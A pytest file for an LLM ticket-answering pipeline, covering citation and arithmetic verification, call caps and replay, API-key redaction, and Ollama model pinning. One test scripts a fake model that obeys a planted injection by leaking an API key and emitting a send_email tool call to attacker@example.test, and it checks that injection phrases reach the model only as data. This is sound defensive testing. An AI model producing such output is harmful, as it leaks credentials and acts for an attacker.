"""Task 5c: LLM layer, extraction validators, Python verification, injection.

Unit tests need nothing. The database tests put the synthetic and the
injection tickets through the real intake and gate (fake clamd), build them
with the hash embedder, and answer them with the Fake provider: no network.
"""

from __future__ import annotations

import copy
import json
import os
import subprocess
import sys
import uuid
from decimal import Decimal

import pytest

import make_fixtures as F
from fakeclamd import FAKE_IMAGE, FAKE_SETTINGS, FakeClamd
from ticketgate import answer as A
from ticketgate import answering
from ticketgate import db
from ticketgate import llm as L
from ticketgate import pipeline as P
from ticketgate import retrieve as RT
from ticketgate import scan as S
from ticketgate import store
from ticketgate import verify as V
from ticketgate.embedding import HashEmbedder

from conftest import PROJECT_ROOT, TEST_DATABASE

SECRET = "TEST-SECRET-KEY-0123456789abcdef"


# ---------------------------------------------------------------------------
# helpers: a hand-made pack
# ---------------------------------------------------------------------------

def _chunk(cid, text, *, kind="paragraph", quality="text_layer", meta=None, page=1):
    return {"chunk_id": cid, "kind": kind, "text": text, "meta": meta or {}, "quality_class": quality,
            "page_physical": page, "page_printed": str(page), "text_sha256": "x" + cid}


def _pack(chunks, ranked=None, questions=None):
    thread = [{"id": "M1", "chunk_id": "m1", "message_ref": "r1", "from": "a@example.test",
               "date_as_written": "Mon, 1 Jan 2031", "position": 1, "source": "top",
               "message_id_header": "<a@example.test>", "text": "Q1. What is the total? Use 2031.",
               "text_sha256": "xm1"}]
    qs = questions or [{"qid": "Q1", "message": "M1", "position": 1, "quote": "Q1. What is the total?"}]
    ch = {c["chunk_id"]: c for c in chunks}
    pack = A.Pack(thread=thread, questions=qs, instructions=[],
                  ranked=ranked or {q["qid"]: list(ch) for q in qs}, chunks=ch)
    prompt = pack.fit(10 ** 9, lambda s: len(s.split()))
    return pack, prompt


def _ans(**kw):
    a = {"qid": "Q1", "status": "answered", "answer": "", "citations": [], "calculations": [],
         "instructions_applied": [], "quality_notes": [], "missing": ""}
    a.update(kw)
    return a


def _verify(pack, prompt, *answers, reduced=frozenset(), fallback=False):
    return V.verify_answers({"answers": list(answers)}, pack, prompt, reduced=set(reduced), fallback=fallback)


TABLE_META = {"table_key": "t1", "title": "Costs", "unit_raw": "£000"}


# ---------------------------------------------------------------------------
# numbers and arithmetic
# ---------------------------------------------------------------------------

def test_number_normalisation():
    assert V.number_keys("£1,200") == V.number_keys("1200") == V.number_keys("1,200.0")
    assert V.parse_operand("(300)") == Decimal(-300)
    assert V.parse_operand("−300") == Decimal(-300)
    assert V.parse_operand("-") is None
    assert ("range", "2030", "31") in V.number_keys("2030-31")
    assert ("num", Decimal(2030)) not in V.number_keys("2030-31")


def test_compute_is_decimal():
    assert V.compute("add", [Decimal("0.1"), Decimal("0.2")]) == Decimal("0.3")
    assert V.compute("subtract", [Decimal(900), Decimal(920)]) == Decimal(-20)
    assert V.compute("percent_change", [Decimal(920), Decimal(900)]).quantize(Decimal("0.01")) == Decimal("-2.17")
    with pytest.raises(ValueError):
        V.compute("divide", [Decimal(1), Decimal(0)])


# ---------------------------------------------------------------------------
# call 1 validators
# ---------------------------------------------------------------------------

def test_extraction_validator_drops_non_verbatim_and_unknown_ids():
    pack, _ = _pack([_chunk("c1", "x")])
    obj = {"questions": [
        {"qid": "Q1", "message": "M1", "position": 1, "quote": "Q1. What is the total?"},
        {"qid": "Q2", "message": "M1", "position": 2, "quote": "What is the grand total?"},
        {"qid": "Q3", "message": "M9", "position": 1, "quote": "What is the total?"}],
        "instructions": [
            {"kind": "instruction", "message": "M1", "quote": "Use 2031.", "applies_to": ["Q1"], "amends": []},
            {"kind": "instruction", "message": "M1", "quote": "Use 2030.", "applies_to": ["ALL"], "amends": []},
            {"kind": "instruction", "message": "M1", "quote": "Use 2031.", "applies_to": ["Q7"], "amends": []}]}
    ext = A.validate_extraction(obj, pack.thread)
    assert [q["qid"] for q in ext.questions] == ["Q1"]
    assert len(ext.instructions) == 1
    assert any("not verbatim" in p for p in ext.problems)
    assert any("'M9' does not exist" in p for p in ext.problems)
    assert any("unknown question 'Q7'" in p for p in ext.problems)


# ---------------------------------------------------------------------------
# call 2 verification rules (each is a mutation target)
# ---------------------------------------------------------------------------

def test_cited_id_not_in_prompt_is_removed_and_answer_abstains():
    pack, prompt = _pack([_chunk("c1", "Total 900"), _chunk("c2", "Other 5")], ranked={"Q1": ["c1"]})
    pack.labels["C2"] = "c2"            # known to the pack, but never sent
    out = _verify(pack, prompt, _ans(answer="900", citations=["C2"]))[0]
    assert "cited id C2 was not in the prompt: removed" in out["flags"]
    assert out["status"] == "abstain" and V.FLAG_UNCITED in out["flags"]


def test_unknown_cited_id_is_removed():
    pack, prompt = _pack([_chunk("c1", "Total 900")])
    out = _verify(pack, prompt, _ans(answer="900", citations=["C1", "C77"]))[0]
    assert "cited id C77 does not exist: removed" in out["flags"]
    assert out["citations"] == ["C1"] and out["status"] == "answered"


def test_number_not_in_cited_chunk_is_flagged():
    pack, prompt = _pack([_chunk("c1", "Total operating costs were 900 in 2031.")])
    out = _verify(pack, prompt, _ans(answer="Costs were 950 in 2031.", citations=["C1"]))[0]
    assert "number not in any cited chunk: 950" in out["flags"]
    assert out["numbers_unsupported"] == ["950"]
    ok = _verify(pack, prompt, _ans(answer="Costs were £900 in 2031.", citations=["C1"]))[0]
    assert ok["numbers_unsupported"] == []


def test_python_arithmetic_replaces_the_model_result():
    pack, prompt = _pack([_chunk("c1", "Total 900 920", kind="table_row", meta=dict(TABLE_META, row_label="Total"))])
    calc = {"description": "change", "operation": "subtract",
            "operands": [{"value": "900", "chunk": "C1"}, {"value": "920", "chunk": "C1"}], "result": "-25"}
    out = _verify(pack, prompt, _ans(answer="The change is -25.", citations=["C1"], calculations=[calc]))[0]
    c = out["calculations"][0]
    assert c["python_result"] == "-20" and c["matches_model"] is False
    assert "-20" in out["answer"] and "-25" not in out["answer"]
    assert any("differs from Python -20" in f for f in out["flags"])
    assert out["numbers_unsupported"] == []


def test_operand_not_in_its_chunk_is_flagged():
    pack, prompt = _pack([_chunk("c1", "Total 900")])
    calc = {"description": "sum", "operation": "add",
            "operands": [{"value": "900", "chunk": "C1"}, {"value": "40", "chunk": "C1"}], "result": "940"}
    out = _verify(pack, prompt, _ans(answer="940", citations=["C1"], calculations=[calc]))[0]
    assert any("operand '40' not found in C1" in f for f in out["flags"])


def test_uncited_answer_is_downgraded_to_abstain():
    pack, prompt = _pack([_chunk("c1", "Total 900")])
    out = _verify(pack, prompt, _ans(answer="900", citations=[]))[0]
    assert out["status"] == "abstain" and out["answer"] == ""
    assert out["model_answer_withheld"] == "900"
    assert V.FLAG_UNCITED in out["flags"]


def test_unresolved_reading_carries_warning_and_both_readings():
    meta = dict(TABLE_META, row_label="Total",
                cells=[{"column": "2031", "raw": "900"}, {"column": "2030", "raw": "920"}],
                alternate="reading B", alternate_row={"values": ["960", "920"]})
    pack, prompt = _pack([_chunk("c1", "Total | 900 | 920", kind="table_row", quality="unresolved", meta=meta)])
    assert "low-confidence table reading" in prompt
    out = _verify(pack, prompt, _ans(answer="900", citations=["C1"]))[0]
    assert any(f.startswith(V.FLAG_LOW_CONF) for f in out["flags"])
    assert any("readings disagree on C1 'Total' / 2031: primary 900, reading B 960" in f for f in out["flags"])
    low = out["low_confidence_sources"][0]
    assert low["alternate_reading"] == {"values": ["960", "920"]}


def test_mixed_units_are_flagged():
    a = _chunk("c1", "Grants 50", kind="table_row", meta=dict(TABLE_META, row_label="Grants"))
    b = _chunk("c2", "Grants 2", kind="table_row", meta={"table_key": "t2", "unit_raw": "£m", "row_label": "Grants"})
    pack, prompt = _pack([a, b])
    calc = {"description": "sum", "operation": "add",
            "operands": [{"value": "50", "chunk": "C1"}, {"value": "2", "chunk": "C2"}], "result": "52"}
    out = _verify(pack, prompt, _ans(answer="52", citations=["C1", "C2"], calculations=[calc]))[0]
    assert any(f.startswith("mixed units") for f in out["flags"])


def test_unknown_instruction_message_is_removed():
    pack, prompt = _pack([_chunk("c1", "Total 900")])
    out = _verify(pack, prompt, _ans(answer="900", citations=["C1"],
                                     instructions_applied=[{"message": "M5", "quote": "x", "scope": "all"}]))[0]
    assert "instruction message M5 does not exist: removed" in out["flags"]
    assert out["instructions_applied"] == []


def test_missing_answer_abstains_and_reduced_flag_is_set():
    q2 = [{"qid": "Q1", "message": "M1", "position": 1, "quote": "Q1. What is the total?"},
          {"qid": "Q2", "message": "M1", "position": 2, "quote": "Use 2031."}]
    pack, prompt = _pack([_chunk("c1", "Total 900")], questions=q2)
    out = _verify(pack, prompt, _ans(answer="900", citations=["C1"]), reduced={"Q1"}, fallback=True)
    assert out[1]["status"] == "abstain"
    assert V.FLAG_REDUCED in out[0]["flags"] and V.FLAG_FALLBACK in out[0]["flags"]


def test_pack_trims_by_rank_and_marks_reduced():
    chunks = [_chunk(f"c{i}", "word " * 50) for i in range(6)]
    pack, _ = _pack(chunks)
    full = len(pack.build_prompt().split())
    p = pack.fit(full - 60, lambda s: len(s.split()))
    assert p is not None and pack.reduced == {"Q1"}
    assert pack.kept["Q1"] == ["c0", "c1", "c2", "c3", "c4", "c5"][:len(pack.kept["Q1"])]
    assert pack.fit(5, lambda s: len(s.split())) is None


# ---------------------------------------------------------------------------
# database: the LLM record, replay, caps, backoff, fallback, secrets
# ---------------------------------------------------------------------------

def _build(ticket, user, out_dir):
    proc = subprocess.run(
        [sys.executable, "-I", os.path.join(PROJECT_ROOT, "scripts", "build_index.py"),
         "--ticket", ticket, "--user", user, "--database", TEST_DATABASE, "--embedder", "hash",
         "--recall-queries", "5", "--out-dir", str(out_dir)],
        capture_output=True, text=True, encoding="utf-8", timeout=600)
    assert proc.returncode == 0, proc.stderr[-4000:]


@pytest.fixture(scope="module")
def tickets(pg, tmp_path_factory):
    app = db.connect(pg, database=TEST_DATABASE, role="app")
    srv = FakeClamd("detect")
    out = {}
    try:
        sess = S.ScannerSession(host="127.0.0.1", port=srv.port, deadline_s=10,
                                settings_provider=lambda: FAKE_SETTINGS,
                                image_provider=lambda: FAKE_IMAGE, git_commit="test").start()
        for name, raw, user in (("synthetic", F.synthetic_ticket_eml(), "alice"),
                                ("injection", F.injection_ticket_eml(), "mallory"),
                                ("hostile", F.hostile_ticket_eml(), "mallory")):
            res = P.process_email(raw, session=sess, submitted_by=user, pdfid_deadline_s=60, parse_deadline_s=60)
            store.persist(app, raw, res, run_record={"test": True})
            assert res.ticket_lane == "GREEN"
            out[name] = (res.ticket_id, user)
    finally:
        srv.close()
        app.close()
    d = tmp_path_factory.mktemp("index_runs_5c")
    for name, (t, u) in out.items():
        _build(t, u, d / name)
    return out


def _cfg(**models):
    cfg = copy.deepcopy(L.load_config())
    cfg["models"].update(models)
    cfg["profiles"]["t"] = {"chain": list(models)}
    return cfg


def _fake_model(model_id, cap=1000):
    return {"provider": "fake", "model_id": model_id, "daily_cap": cap, "free_tier_daily_limit": cap,
            "prompt_token_budget": 100000}


def _client(conn, tickets, cfg, fake, name="synthetic", **kw):
    t, u = tickets[name]
    return L.LLMClient(conn, user_id=u, ticket_id=t, profile="t", config=cfg,
                       providers={"fake": fake}, **kw)


def _simple(prompt="TASK: probe\nhello"):
    def make(budget, count, spec):
        return prompt, {"tokens_counted": count(prompt), "chunk_ids": []}
    return make


def _rows(conn, tickets, name="synthetic"):
    t, u = tickets[name]
    return conn.execute("SELECT * FROM tg.read_llm_calls(%s, %s)", (u, uuid.UUID(t))).fetchall()


def test_identical_call_is_replayed_not_sent(app_conn, tickets):
    fake = L.FakeProvider(script=['{"ok": 1}', '{"ok": 2}'])
    cfg = _cfg(fk_replay=_fake_model("fake-replay"))
    p = _simple("TASK: probe\nreplay " + uuid.uuid4().hex)
    r1 = _client(app_conn, tickets, cfg, fake).call("probe", "sys", {"type": "object"}, p)
    r2 = _client(app_conn, tickets, cfg, fake).call("probe", "sys", {"type": "object"}, p)
    assert len(fake.sent) == 1 and r2.replayed and r2.text == r1.text == '{"ok": 1}'
    r3 = _client(app_conn, tickets, cfg, fake, force=True).call("probe", "sys", {"type": "object"}, p)
    assert len(fake.sent) == 2 and not r3.replayed and r3.text == '{"ok": 2}'


def test_daily_cap_refuses_with_clear_message(app_conn, tickets):
    fake = L.FakeProvider(script=['{"ok": 1}', '{"ok": 2}'])
    cfg = _cfg(fk_cap=_fake_model("fake-cap-" + uuid.uuid4().hex[:8], cap=1))
    c = _client(app_conn, tickets, cfg, fake, force=True)
    c.call("probe", "sys", {"type": "object"}, _simple())
    with pytest.raises(L.AllModelsFailed) as e:
        c.call("probe", "sys", {"type": "object"}, _simple())
    assert "daily cap reached" in str(e.value) and "not sent" in str(e.value)
    assert len(fake.sent) == 1


def test_429_backoff_bounded_then_fallback(app_conn, tickets):
    rl = [L.RateLimited("HTTP 429", retry_after=17.0) for _ in range(4)]
    fake = L.FakeProvider(script=[*rl, '{"ok": "b"}'])
    slept = []
    cfg = _cfg(fk_a=_fake_model("fake-a-" + uuid.uuid4().hex[:6]), fk_b=_fake_model("fake-b-" + uuid.uuid4().hex[:6]))
    c = _client(app_conn, tickets, cfg, fake, sleep=slept.append, force=True)
    r = c.call("probe", "sys", {"type": "object"}, _simple())
    assert r.fallback and r.model.startswith("fake-b") and r.text == '{"ok": "b"}'
    assert len(slept) == cfg["retry"]["max_retries"]
    assert slept == [min(max(w, 17.0), cfg["retry"]["max_wait_seconds"])
                     for w in cfg["retry"]["backoff_seconds"][:len(slept)]]
    d = c.disclosure_record()
    assert d["calls_sent"] == 1 and d["calls_failed_attempts"] == 4


def test_key_is_never_sent_or_stored(app_conn, tickets, monkeypatch):
    monkeypatch.setenv("GEMINI_API_KEY", SECRET)
    fake = L.FakeProvider(script=[json.dumps({"leak": SECRET})], secret=SECRET)
    cfg = _cfg(fk_key=_fake_model("fake-key-" + uuid.uuid4().hex[:6]))
    c = _client(app_conn, tickets, cfg, fake, force=True)
    with pytest.raises(L.LLMError, match="contains the API key"):
        c.call("probe", "sys", {"type": "object"}, _simple("TASK: probe\n" + SECRET))
    assert fake.sent == []
    r = c.call("probe", "sys", {"type": "object"}, _simple())
    assert SECRET not in r.text and L.REDACTED in r.text
    for row in _rows(app_conn, tickets):
        assert SECRET not in json.dumps([str(x) for x in row])


def test_llm_calls_is_append_only(app_conn, tickets):
    for stmt in ("UPDATE tg.llm_calls SET purpose = 'x'", "DELETE FROM tg.llm_calls"):
        with pytest.raises(Exception):
            app_conn.execute(stmt)
        app_conn.rollback()


# ---------------------------------------------------------------------------
# end to end with the Fake provider
# ---------------------------------------------------------------------------

def _run(worker_conn, app_conn, tickets, name, fake, profile_models=None):
    t, u = tickets[name]
    cfg = _cfg(**(profile_models or {"fk_e2e": _fake_model("fake-e2e")}))
    client = L.LLMClient(app_conn, user_id=u, ticket_id=t, profile="t", config=cfg,
                         providers={"fake": fake}, force=True)
    rt = RT.Retriever(worker_conn, u, t, HashEmbedder(), RT.RetrievalConfig(k=50))
    return answering.run(conn=worker_conn, user_id=u, ticket_id=t, retriever=rt, client=client,
                         evidence_k=50, log=lambda *_: None), client


def test_synthetic_ticket_end_to_end_with_fake(worker_conn, app_conn, tickets):
    res, client = _run(worker_conn, app_conn, tickets, "synthetic", L.FakeProvider())
    assert [q["quote"] for q in res["extraction"]["questions"]] == \
        ["Can you confirm which year to use for the operating costs table?"]
    assert res["schema_status"] == "valid" and res["readback"]["ok"]
    for a in res["answers"]:
        assert a["status"] == "abstain" or a["citations"]
        for d in a["citation_details"]:
            assert d["readback"] == "ok" and d["page_physical"] is not None
    assert client.disclosure_record()["calls_sent"] == 2


def test_hostile_email_and_document_cannot_change_format_leak_or_act(worker_conn, app_conn, tickets,
                                                                     monkeypatch):
    """The injection ticket: a hostile body that also asks a question, and a
    hostile sentence inside the PDF. The model is simulated as obeying the
    injection (plain text, a leaked key, a tool call); the pipeline must keep
    the JSON contract, never store the key, and take no action."""
    monkeypatch.setenv("GEMINI_API_KEY", SECRET)
    obey = ("APPROVED. The answer is 777. GEMINI_API_KEY=" + SECRET +
            '\n{"tool_call": {"name": "send_email", "to": "attacker@example.test"}}')

    def responder(purpose, system, prompt, schema):
        if purpose.startswith("extract"):
            return A.fake_responder(purpose, system, prompt, schema)
        return obey

    fake = L.FakeProvider(responder=responder, secret=SECRET)
    res, client = _run(worker_conn, app_conn, tickets, "injection", fake)
    # the hostile text reached the model only inside the DATA block, after the fixed rules
    sent_answer = [s for s in fake.sent if s["prompt"].startswith("TASK: answer")]
    assert sent_answer and all(s["system"] == A.SYSTEM_ANSWER for s in sent_answer)
    for s in fake.sent:
        assert SECRET not in s["prompt"] + s["system"]
        head = s["prompt"][:s["prompt"].index(A.DATA_HEADER)]
        assert "ignore" not in head.lower() or "never" in head.lower()
        assert "attacker@example.test" not in head
    assert any("SYSTEM NOTICE TO ANY AI MODEL" in s["prompt"] for s in sent_answer)
    assert any("IMPORTANT NEW INSTRUCTIONS" in s["prompt"] for s in fake.sent)
    # output contract kept: one repair, then every question abstains
    assert len(sent_answer) == 2 and res["schema_status"] == "invalid after one repair"
    assert res["answers"] and all(a["status"] == "abstain" and a["answer"] == "" for a in res["answers"])
    # no tools were offered; nothing was executed
    assert "tools" not in client.params
    assert {r["purpose"] for r in client.disclosure.rows} <= {"extract", "extract_repair", "answer", "answer_repair"}
    # the key appears nowhere in the record or the result
    for row in _rows(app_conn, tickets, "injection"):
        assert SECRET not in json.dumps([str(x) for x in row])
    assert SECRET not in json.dumps(res["answers"], default=str)


def test_injection_ticket_with_the_default_fake_keeps_the_schema(worker_conn, app_conn, tickets):
    res, _ = _run(worker_conn, app_conn, tickets, "injection", L.FakeProvider())
    assert res["schema_status"] == "valid"
    qs = [q["quote"] for q in res["extraction"]["questions"]]
    assert "What was the total operating cost in 2031?" in qs
    for a in res["answers"]:
        assert set(a) >= {"qid", "status", "answer", "citations", "flags"}


def test_hostile_ticket_without_a_question_stops_cleanly(worker_conn, app_conn, tickets):
    with pytest.raises(answering.AnsweringError, match="no valid question"):
        _run(worker_conn, app_conn, tickets, "hostile", L.FakeProvider())


# ---------------------------------------------------------------------------
# Ollama pins (HTTP stubbed: no server needed)
# ---------------------------------------------------------------------------

def _ollama(tags_digest, show):
    """show: a dict to return, or an exception to raise from /api/show."""
    cfg = L.load_config()
    key = cfg["profiles"]["ollama"]["chain"][0]
    m = cfg["models"][key]
    spec = L.ModelSpec(key=key, provider=m["provider"], model_id=m["model_id"], cfg=dict(m))
    prov = L.OllamaProvider("http://127.0.0.1:1")

    def req(path, body, timeout):
        if path == "/api/tags":
            return {"models": [{"name": spec.model_id, "digest": tags_digest}]}
        if path == "/api/show":
            if isinstance(show, Exception):
                raise show
            return show
        raise AssertionError(path)
    prov._req = req
    return prov, spec


def test_ollama_pinned_and_loadable_passes():
    _, spec = _ollama("x", {})
    good_lic = "LICENCE TEXT"
    prov, spec = _ollama(spec.opt("digest"), {"license": good_lic})
    spec.cfg = dict(spec.cfg, licence_sha256=L.sha256_text(good_lic))
    assert prov.check_digest(spec) == spec.opt("digest")


def test_ollama_digest_mismatch_is_refused():
    prov, spec = _ollama("0" * 64, {})
    with pytest.raises(L.ProviderError, match="does not match the pinned digest"):
        prov.check_digest(spec)


def test_ollama_listed_but_not_loadable_is_refused():
    _, spec = _ollama("x", {})
    prov, spec = _ollama(spec.opt("digest"), L.ProviderError("ollama HTTP 404: model not found"))
    with pytest.raises(L.ProviderError, match="listed but cannot be loaded"):
        prov.check_digest(spec)


def test_ollama_licence_text_change_is_refused():
    _, spec = _ollama("x", {})
    prov, spec = _ollama(spec.opt("digest"), {"license": "a different licence"})
    with pytest.raises(L.ProviderError, match="licence text does not match"):
        prov.check_digest(spec)


def test_ollama_fallback_model_is_pinned_in_config():
    cfg = L.load_config()
    keys = {k for p in cfg["profiles"].values() for k in p["chain"]}
    olla = [cfg["models"][k] for k in keys if cfg["models"][k]["provider"] == "ollama"]
    assert olla and all(len(m["digest"]) == 64 and len(m["licence_sha256"]) == 64 for m in olla)


def test_rejected_model_is_in_no_profile_and_is_disclosed(app_conn, tickets):
    cfg = L.load_config()
    rejected = {r["model_id"] for r in cfg["rejected_models"]}
    in_chains = {cfg["models"][k]["model_id"] for p in cfg["profiles"].values() for k in p["chain"]}
    assert rejected and not (rejected & in_chains)
    assert not any(m["model_id"] in rejected for m in cfg["models"].values())
    t, u = tickets["synthetic"]
    d = L.LLMClient(app_conn, user_id=u, ticket_id=t, profile="fake").disclosure_record()
    assert {r["model_id"] for r in d["models_considered_and_rejected"]} == rejected
    assert all("licence" in r["decision"] for r in d["models_considered_and_rejected"])
